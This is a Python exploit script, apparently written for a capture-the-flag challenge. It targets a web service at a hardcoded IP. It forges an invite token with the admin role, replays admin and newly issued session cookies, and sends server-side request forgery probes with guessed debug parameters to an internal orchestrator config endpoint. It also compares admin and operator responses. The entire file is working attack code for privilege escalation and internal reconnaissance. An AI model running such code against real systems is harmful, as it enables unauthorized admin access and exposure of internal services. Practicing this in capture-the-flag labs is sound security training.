import sys,time,json,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
from invite_client import make_invite
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
OP=token("operator")
def req(method, path, cookie=None, data=None, headers=None, show_headers=False):
    hdr={}
    if cookie: hdr["Cookie"]="ct_session="+cookie
    if headers: hdr.update(headers)
    body=None
    if data is not None: hdr["Content-Type"]="application/json"; body=json.dumps(data).encode()
    r=urllib.request.Request(B+path, data=body, headers=hdr, method=method)
    try:
        with urllib.request.urlopen(r, timeout=12) as resp: return resp.status, dict(resp.headers), resp.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, dict(e.headers), e.read().decode(errors="replace")
    except Exception as e: return -1, {}, str(e)
inv=make_invite({"email":"agent72@example.com","role":"admin","scope":"backoffice","exp":int(time.time())+7200})
print("== invite accept WITH admin cookie ==", flush=True)
st,h,b=req("POST","/api/invite/accept",ADMIN,{"token":inv})
print(st, "headers:", {k:v for k,v in h.items() if k.lower() not in ("date","content-length","content-type")}, "body:", b[:300], flush=True); time.sleep(0.8)
print("== invite accept again with that new cookie ==", flush=True)
sc=h.get("Set-Cookie",""); tok2=sc.split("ct_session=")[1].split(";")[0] if "ct_session=" in sc else ""
if tok2:
    st2,h2,b2=req("POST","/api/invite/accept",tok2,{"token":inv})
    print(st2, {k:v for k,v in h2.items() if k.lower() not in ("date","content-length","content-type")}, b2[:200], flush=True); time.sleep(0.8)
print("== OPTIONS allow headers ==", flush=True)
for p in ["/","/api/probe","/api/invite/accept"]:
    st,h,b=req("OPTIONS",p,ADMIN)
    print("OPTIONS",p,st,"Allow:",h.get("Allow"),flush=True); time.sleep(0.6)
print("== probe fields/admin extras ==", flush=True)
base=probe("http://orchestrator:9000/config", ADMIN)[1]
for extra in [{"include_headers":True},{"headers":True},{"debug":True},{"verbose":True},{"raw":True},{"full":True},{"show_headers":True},{"resp_headers":True},{"meta":True},{"with_headers":True}]:
    body={"url":"http://orchestrator:9000/config"}; body.update(extra)
    st,h,b=req("POST","/api/probe",ADMIN,body)
    print("probe",list(extra)[0],"->",st,"body_same" if b.strip()==base.strip() else "DIFF", len(b), b[:160] if b.strip()!=base.strip() else "", "hdrs:", {k:v for k,v in h.items() if k.lower().startswith("x-")}, flush=True)
    time.sleep(0.6)
print("== probe response headers admin vs operator ==", flush=True)
for who,t in [("admin",ADMIN),("op",OP)]:
    st,h,b=req("POST","/api/probe",t,{"url":"http://orchestrator:9000/health"})
    print(who,st,{k:v for k,v in h.items() if k.lower() not in ("date","content-length","content-type","server","connection")},b[:120],flush=True); time.sleep(0.6)
print("DONE")
